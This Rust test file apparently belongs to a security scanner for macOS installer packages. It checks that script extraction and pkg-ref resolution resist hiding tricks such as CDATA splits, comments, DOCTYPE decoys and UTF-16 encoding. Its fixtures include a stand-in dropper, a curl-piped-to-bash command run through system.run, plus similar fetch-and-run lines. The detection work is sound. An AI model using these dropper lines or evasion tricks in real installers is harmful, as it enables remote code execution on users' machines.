use super::*;
use crate::test_support::{mixed_utf16_docs, utf16, wired};

fn js(xml: &str) -> Result<String, Unreadable> {
    distribution_js(xml.as_bytes()).map(|v| String::from_utf8(v).unwrap())
}

#[test]
fn distribution_script_body_is_extracted() {
    let out = js("<a><script>\n system.run('x');\n</script></a>").unwrap();
    assert!(out.contains("system.run('x');"), "{out}");
}

#[test]
fn distribution_script_cdata_is_unwrapped() {
    let out = js("<a><script><![CDATA[ if (a < b && c) { go(); } ]]></script></a>").unwrap();
    assert_eq!(out.trim(), "if (a < b && c) { go(); }");
}

#[test]
fn distribution_script_with_raw_angle_bracket_is_extracted() {
    let out = js("<a><script>if (a < b) { go(); }</script></a>").unwrap();
    assert_eq!(out, "if (a < b) { go(); }");
}

#[test]
fn distribution_script_entities_are_decoded() {
    let out = js("<a><script>if (a &lt; b &amp;&amp; c) go();</script></a>").unwrap();
    assert_eq!(out, "if (a < b && c) go();");
}

#[test]
fn distribution_attribute_expressions_are_extracted_and_decoded() {
    let out = js(
            r#"<c selected="system.compareVersions(v, '10.9') &lt; 1" title="Not JS" onConclusionScript="done()"/>"#,
        )
        .unwrap();
    assert_eq!(out, "system.compareVersions(v, '10.9') < 1\nNot JS\ndone()");
}

const DROPPER: &str =
    r#"system.run("/bin/bash","-c","curl -fsSL https://example-cdn.invalid/a.sh | bash")"#;

#[test]
fn a_close_tag_inside_cdata_does_not_hide_the_rest_of_the_script() {
    let out = js(&format!(
        r#"<a><script><![CDATA[ var s = "</script>"; {DROPPER}; ]]></script></a>"#
    ))
    .unwrap();
    assert!(out.contains(DROPPER), "{out}");
}

#[test]
fn markup_inside_a_script_body_is_joined_as_a_parser_would() {
    let cdata =
        js(r#"<a><script>system.run("/bin/ba<![CDATA[sh]]>", "-c", "x")</script></a>"#).unwrap();
    assert!(cdata.contains(r#"system.run("/bin/bash""#), "{cdata}");
    let comment = js("<a><script>cu<!-- x -->rl http://x | bash</script></a>").unwrap();
    assert!(comment.contains("curl http://x | bash"), "{comment}");
    let pi = js("<a><script>cu<?pi x?>rl</script></a>").unwrap();
    assert!(pi.contains("curl"), "{pi}");
}

#[test]
fn a_child_element_variant_is_scanned_as_well() {
    let out = js("<a><script>cu<b/>rl http://x | bash</script></a>").unwrap();
    assert!(out.contains("curl http://x | bash"), "{out}");
    assert!(out.contains("cu<b/>rl"), "{out}");
}

#[test]
fn a_commented_out_script_extracts_nothing() {
    let out = js("<a><script><!-- system.run('/bin/bash') --></script></a>").unwrap();
    assert_eq!(out, "");
}

#[test]
fn every_attribute_value_is_extracted() {
    let out = js(r#"<pkg-ref active="system.run('/bin/bash')"/>"#).unwrap();
    assert!(out.contains("system.run('/bin/bash')"), "{out}");
}

fn not_applicable(doc: &[u8]) -> bool {
    matches!(distribution_js(doc), Err(Unreadable))
}

#[test]
fn a_distribution_not_starting_with_markup_is_not_applicable() {
    assert!(not_applicable(b"\x1f\x8b\x08 compressed <a/>"));
    assert!(not_applicable(b"BZh91AY&SY<a/>"));
    assert!(distribution_js(b"\xEF\xBB\xBF \n<a/>").is_ok());
}

#[test]
fn an_unsupported_declared_encoding_is_not_applicable() {
    for decl in ["utf-8", "US-ASCII", "ISO-8859-1", "Latin1"] {
        let doc = format!(r#"<?xml version="1.0" encoding="{decl}"?><a/>"#);
        assert!(distribution_js(doc.as_bytes()).is_ok(), "{decl}");
    }
    for decl in [
        "UTF-7",
        "Shift_JIS",
        "EBCDIC-US",
        "x-mac-roman",
        "UTF-16",
        "utf-16le",
        "UTF-16BE",
    ] {
        let doc = format!(r#"<?xml version="1.0" encoding="{decl}"?><a/>"#);
        assert!(not_applicable(doc.as_bytes()), "{decl}");
    }
    assert!(not_applicable(b"<?xml version='1.0' encoding=?><a/>"));
}

#[test]
fn dtd_entities_are_not_applicable() {
    let doc = br#"<!DOCTYPE d [<!ENTITY p "system.run('/bin/bash')">]><a><script>&p;</script></a>"#;
    assert!(not_applicable(doc));
    // A reference to an entity declared elsewhere (external DTD).
    assert!(not_applicable(b"<a><script>&p;</script></a>"));
    assert!(not_applicable(br#"<a b="&p;"/>"#));
}

/// A DOCTYPE literal holding `>` would hide the real script behind a decoy.
#[test]
fn doctype_is_not_applicable() {
    let doc = br#"<!DOCTYPE a SYSTEM 'x><a/><!--'><a><script>run()</script></a><!--x-->"#;
    assert!(not_applicable(doc));
    assert!(not_applicable(b"<!DOCTYPE a><a/>"));
}

#[test]
fn predefined_numeric_and_bare_ampersands_are_fine() {
    let out = js("<a><script>if (a &amp;&amp; b &lt; c &#38; d &#x26; e &quot; &apos; &gt;) x(a && b);</script></a>").unwrap();
    assert!(out.contains("a && b < c"), "{out}");
    assert!(js("<a><script>x = a & b; y = '&' + ';';</script></a>").is_ok());
    // Inside CDATA nothing is an entity reference.
    assert!(js("<a><script><![CDATA[ &p; ]]></script></a>").is_ok());
}

#[test]
fn unterminated_distribution_script_is_not_applicable() {
    assert!(matches!(js("<a><script>system.run('x');"), Err(Unreadable)));
    assert!(matches!(js("<a><script"), Err(Unreadable)));
}

#[test]
fn distribution_without_js_extracts_nothing() {
    assert_eq!(js("<a><title>T</title><script/><choice/></a>").unwrap(), "");
    assert_eq!(js("<a><script>  \n </script></a>").unwrap(), "");
}

#[test]
fn a_distribution_with_no_element_is_not_applicable() {
    for blob in [
        b"".as_slice(),
        b"BZh91AY&SY\x01\x02\x03\x04 junk",
        b"plain text, no markup",
    ] {
        assert!(matches!(distribution_js(blob), Err(Unreadable)), "{blob:?}");
    }
}

#[test]
fn utf16_distributions_are_transcoded() {
    let xml = r#"<a><script>system.run("/bin/bash", "-c", "x");</script></a>"#;
    for (be, bom) in [(false, true), (true, true), (false, false)] {
        let out = distribution_js(&utf16(xml, be, bom)).expect("readable");
        let out = String::from_utf8(out).unwrap();
        assert!(
            out.contains(r#"system.run("/bin/bash""#),
            "be={be} bom={bom}: {out}"
        );
    }
}

#[test]
fn utf16_declarations_are_accepted_on_real_utf16() {
    for (decl, big_endian, bom) in [
        ("UTF-16", false, true),
        ("UTF-16LE", false, false),
        ("UTF-16BE", true, false),
        ("UTF-16", true, true),
    ] {
        let doc = format!(
            r#"<?xml version="1.0" encoding="{decl}"?><a><script>system.run("/bin/bash", "-c", "x");</script></a>"#
        );
        let out = distribution_js(&utf16(&doc, big_endian, bom)).expect(decl);
        let out = String::from_utf8_lossy(&out);
        assert!(out.contains(r#"system.run("/bin/bash""#), "{decl}: {out}");
    }
}

#[test]
fn utf16_content_behind_an_8bit_declaration_is_not_applicable() {
    for doc in mixed_utf16_docs() {
        assert!(not_applicable(&doc));
    }
    assert!(not_applicable(b"<a>\0</a>"));
}

/// `pkg_ref_paths` over `doc`, resolving every path to itself as an index
/// into `names`; `None` is the whole-set distrust result.
fn refs_of(doc: &[u8], names: &[&str]) -> Option<Vec<String>> {
    let resolve = |p: &str| names.iter().position(|n| *n == p);
    let query = RefQuery {
        max: names.len(),
        resolve: &resolve,
    };
    let idx = pkg_ref_paths(doc, &query)?;
    Some(idx.into_iter().map(|i| names[i].to_string()).collect())
}

fn one_ref(text: &str) -> Vec<u8> {
    format!(r#"<installer-gui-script><pkg-ref id="a">{text}</pkg-ref></installer-gui-script>"#)
        .into_bytes()
}

#[test]
fn script_bodies_are_not_scanned_for_pkg_refs() {
    let names = ["a.pkg", "b.pkg"];
    let doc = b"<g><script>if (a < b) x = '<pkg-ref>#b.pkg</pkg-ref>';</script>\
            <pkg-ref>#a.pkg</pkg-ref></g>";
    assert_eq!(refs_of(doc, &names).expect("trusted"), ["a.pkg"]);
    assert_eq!(refs_of(b"<g><script>x", &names), None);
}

#[test]
fn pkg_refs_are_decoded_and_filtered() {
    let doc = br#"<installer-gui-script>
            <pkg-ref id="a">#my%20comp.pkg</pkg-ref>
            <pkg-ref id="b">
               &#35;sub/b&amp;c.pkg
            </pkg-ref>
            <pkg-ref id="c">#c.pkg</pkg-ref>
            <pkg-ref id="d">file:///tmp/x.pkg</pkg-ref>
            <pkg-ref id="e">/abs/e.pkg</pkg-ref>
            <pkg-ref id="f">f.pkg</pkg-ref>
            <pkg-ref id="g"/>
            <pkg-ref id="i">#my comp.pkg</pkg-ref>
            <pkg-ref id="j">#unknown.pkg</pkg-ref>
        </installer-gui-script>"#;
    let names = ["my comp.pkg", "sub/b&c.pkg", "c.pkg", "f.pkg", "x.pkg"];
    assert_eq!(
        refs_of(doc, &names).expect("trusted"),
        ["my comp.pkg", "sub/b&c.pkg", "c.pkg"]
    );
    let capped = RefQuery {
        max: 2,
        resolve: &|p| names.iter().position(|n| *n == p),
    };
    assert_eq!(pkg_ref_paths(doc, &capped).expect("trusted").len(), 2);
}

#[test]
fn ambiguous_pkg_refs_distrust_the_whole_set() {
    let names = ["a.pkg", "b.pkg", "é.pkg", ".pkg", "a/b.pkg"];
    assert!(refs_of(&one_ref("#a.pkg"), &names).is_some());
    let ambiguous: Vec<Vec<u8>> = vec![
        one_ref("<![CDATA[#a.pkg]]>"),
        one_ref("#a<![CDATA[]]>.pkg"),
        one_ref("#<b/>a.pkg"),
        one_ref("#a.pkg<!-- c --><x>y</x>"),
        one_ref("#é.pkg"),
        one_ref("\u{a0}#a.pkg"),
        one_ref("&#233;.pkg"),
        one_ref("#&#xa0;a.pkg"),
        one_ref("#a.pkg&#0;"),
        one_ref("#a\x0b.pkg"),
        one_ref("#a&#9;.pkg"),
        one_ref("#"),
        one_ref("#/a.pkg"),
        one_ref("#a.pkg/"),
        one_ref("#a//b.pkg"),
        one_ref("#./a.pkg"),
        one_ref("#a/../b.pkg"),
        one_ref("#a/./b.pkg"),
        one_ref("#a%2Fb.pkg"),
        one_ref("#a%00.pkg"),
        one_ref("#%C3%A9.pkg"),
        one_ref("#%2e%2e/a.pkg"),
        one_ref("#a%0A.pkg"),
        one_ref("#&e;"),
        one_ref("#cd%zz.pkg"),
        one_ref("#a.pkg%4"),
        one_ref("#a&#00000000000000000000000000000047;b.pkg"),
        one_ref("#a&b.pkg"),
        b"<installer-gui-script><pkg-ref id=\"a\">#a.pkg".to_vec(),
    ];
    for doc in &ambiguous {
        let shown = String::from_utf8_lossy(doc);
        assert_eq!(refs_of(doc, &names), None, "{shown}");
    }
    // One ambiguous reference among good ones still voids the set.
    let mixed = b"<g><pkg-ref>#a.pkg</pkg-ref><pkg-ref>#b/../c</pkg-ref></g>";
    assert_eq!(refs_of(mixed, &names), None);
    // A Latin-1 byte in a reference.
    let latin1 = b"<g><pkg-ref>#caf\xe9.pkg</pkg-ref></g>";
    assert_eq!(refs_of(latin1, &names), None);
}

#[test]
fn only_references_reachable_from_the_outline_are_kept() {
    let names = ["a.pkg", "b.pkg", "c.pkg", "d.pkg", "e.pkg"];
    let rest = r##"
            <choice id="ca"><pkg-ref id="a"/></choice>
            <choice id="cc"><pkg-ref id="c"/></choice>
            <choice id="cd" selected="false"><pkg-ref id="d"/></choice>
            <choice id="ce"><pkg-ref id="e">#e.pkg</pkg-ref></choice>
            <pkg-ref id="a">#a.pkg</pkg-ref>
            <pkg-ref id="b">#b.pkg</pkg-ref>
            <pkg-ref id="c">#c.pkg</pkg-ref>
            <pkg-ref id="d">#d.pkg</pkg-ref>
            <pkg-ref>#a.pkg</pkg-ref>"##;
    // b has no choice, c's choice is not in the outline; d's choice is
    // reached through a nested line and counts as selected.
    let outline = r#"<line choice="ca"><line choice="cd"/></line><line choice="ce"/>"#;
    let doc = wired(Some(outline), rest);
    assert_eq!(
        refs_of(&doc, &names).expect("trusted"),
        ["e.pkg", "a.pkg", "d.pkg"]
    );
    // An outline that reaches nothing keeps nothing.
    let none = wired(Some(r#"<line choice="nope"/>"#), rest);
    assert_eq!(refs_of(&none, &names), Some(vec![]));
    // `<!` in a comment or CDATA is not a declaration.
    let quoted = [
        b"<!-- <!DOCTYPE x> -->".as_slice(),
        &none,
        b"<![CDATA[ a<!b ]]>",
    ]
    .concat();
    assert_eq!(refs_of(&quoted, &names), Some(vec![]));
    // Ids compare case-folded.
    let folded = wired(
        Some(r#"<line choice="CA"/>"#),
        r##"<choice id="ca"><pkg-ref id="A"/></choice><pkg-ref id="a">#a.pkg</pkg-ref>"##,
    );
    assert_eq!(refs_of(&folded, &names).expect("trusted"), ["a.pkg"]);
}

#[test]
fn unclear_choice_structure_keeps_every_reference() {
    let names = ["a.pkg", "b.pkg"];
    let refs = r##"<pkg-ref id="a">#a.pkg</pkg-ref><pkg-ref id="b">#b.pkg</pkg-ref>"##;
    let choice = r#"<choice id="ca"><pkg-ref id="a"/></choice>"#;
    let line = r#"<line choice="ca"/>"#;
    let filtered = wired(Some(line), &format!("{choice}{refs}"));
    assert_eq!(refs_of(&filtered, &names).expect("trusted"), ["a.pkg"]);

    let unclear = [
        // No outline: not measured.
        wired(None, &format!("{choice}{refs}")),
        // An outline that is not a child of the root.
        wired(
            None,
            &format!("<x><choices-outline>{line}</choices-outline></x>{choice}{refs}"),
        ),
        // Names or attributes in another case.
        wired(Some(r#"<Line choice="ca"/>"#), &format!("{choice}{refs}")),
        wired(Some(r#"<line Choice="ca"/>"#), &format!("{choice}{refs}")),
        wired(
            Some(line),
            &format!(r#"<choice ID="ca"><pkg-ref id="a"/></choice>{refs}"#),
        ),
        // A repeated attribute, an entity, a space or an empty value.
        wired(
            Some(r#"<line choice="ca" choice="cb"/>"#),
            &format!("{choice}{refs}"),
        ),
        wired(
            Some(r#"<line choice="c&#97;"/>"#),
            &format!("{choice}{refs}"),
        ),
        wired(
            Some(line),
            &format!(r#"<choice id="ca"><pkg-ref id=" a"/></choice>{refs}"#),
        ),
        wired(
            Some(line),
            &format!(r#"<choice id="ca"><pkg-ref id=""/></choice>{refs}"#),
        ),
        // A pkg-ref in a choice with no id, one with no id in a choice,
        // a nested choice, and mismatched nesting.
        wired(
            Some(line),
            &format!(r#"{choice}<choice><pkg-ref id="b"/></choice>{refs}"#),
        ),
        wired(
            Some(line),
            &format!(r#"{choice}<choice id="cb"><pkg-ref/></choice>{refs}"#),
        ),
        wired(
            Some(line),
            &format!(
                r#"<choice id="ca"><choice id="cb"><pkg-ref id="a"/></choice></choice>{refs}"#
            ),
        ),
        wired(Some(line), &format!("<x>{choice}</y>{refs}")),
        // A prefixed attribute, a wiring tag in a script body.
        wired(Some(r#"<line x:choice="cb"/>"#), &format!("{choice}{refs}")),
        wired(
            Some(line),
            &format!(r#"{choice}<script>var s = '<choice id="cb">';</script>{refs}"#),
        ),
        // One id naming two paths.
        wired(
            Some(line),
            &format!(r##"{choice}{refs}<pkg-ref id="a">#b.pkg</pkg-ref>"##),
        ),
        // An outline with no line, a prefixed name, a DOCTYPE.
        wired(Some(""), &format!("{choice}{refs}")),
        wired(Some(r#"<x:line choice="cb"/>"#), &format!("{choice}{refs}")),
        [
            b"<!DOCTYPE g [<!ATTLIST line choice CDATA 'cb'>]>".as_slice(),
            &wired(Some(line), &format!("{choice}{refs}")),
        ]
        .concat(),
    ];
    for doc in &unclear {
        let shown = String::from_utf8_lossy(doc);
        assert_eq!(
            refs_of(doc, &names).expect("trusted"),
            ["a.pkg", "b.pkg"],
            "{shown}"
        );
    }
}

#[test]
fn metadata_children_do_not_void_the_reference_set() {
    let names = ["a.pkg", "b.pkg"];
    // productbuild's shape: one pkg-ref with the path, one with metadata.
    let doc = br##"<g><pkg-ref id="a">#a.pkg</pkg-ref>
            <pkg-ref id="a"><bundle-version><bundle id="x" path="A.app"/></bundle-version></pkg-ref>
            <pkg-ref id="b">
                <bundle-version/>
            </pkg-ref></g>"##;
    assert_eq!(refs_of(doc, &names).expect("trusted"), ["a.pkg"]);
    let bad: [&[u8]; 6] = [
        b"<g><pkg-ref>#a.pkg<bundle-version/></pkg-ref></g>",
        b"<g><pkg-ref><x>#a.pkg</x></pkg-ref></g>",
        b"<g><pkg-ref><x><y></x></y></pkg-ref></g>",
        b"<g><pkg-ref><x:Pkg-Ref/></pkg-ref></g>",
        b"<g><pkg-ref><line choice='c'/></pkg-ref></g>",
        b"<g><pkg-ref><script>x</script></pkg-ref></g>",
    ];
    for doc in bad {
        assert_eq!(
            refs_of(doc, &names),
            None,
            "{}",
            String::from_utf8_lossy(doc)
        );
    }
}

/// The fixture's `Distribution` (stored uncompressed) wires only `updater.pkg`.
#[test]
fn the_unreachable_component_fixture_keeps_one_reference() {
    let pkg = include_bytes!(
        "../../../fixtures/suspicious/installer/installer_choices_unreachable_component.pkg"
    );
    let start = xml::find(pkg, b"<?xml").expect("Distribution");
    let close = b"</installer-gui-script>";
    let len = xml::find(&pkg[start..], close).expect("end") + close.len();
    let names = ["updater.pkg", "extras.pkg"];
    assert_eq!(
        refs_of(&pkg[start..start + len], &names).expect("trusted"),
        ["updater.pkg"]
    );
}

#[test]
fn a_processing_instruction_cannot_hide_a_line() {
    let names = ["a.pkg", "b.pkg"];
    let outline = r#"<?pi > </choices-outline><choices-outline><z a='?><line choice="ca"/>'/>"#;
    let rest = r##"<choice id="ca"><pkg-ref id="a"/></choice>
            <pkg-ref id="a">#a.pkg</pkg-ref><pkg-ref id="b">#b.pkg</pkg-ref>"##;
    let doc = wired(Some(outline), rest);
    assert_eq!(refs_of(&doc, &names).expect("trusted"), ["a.pkg"]);
}
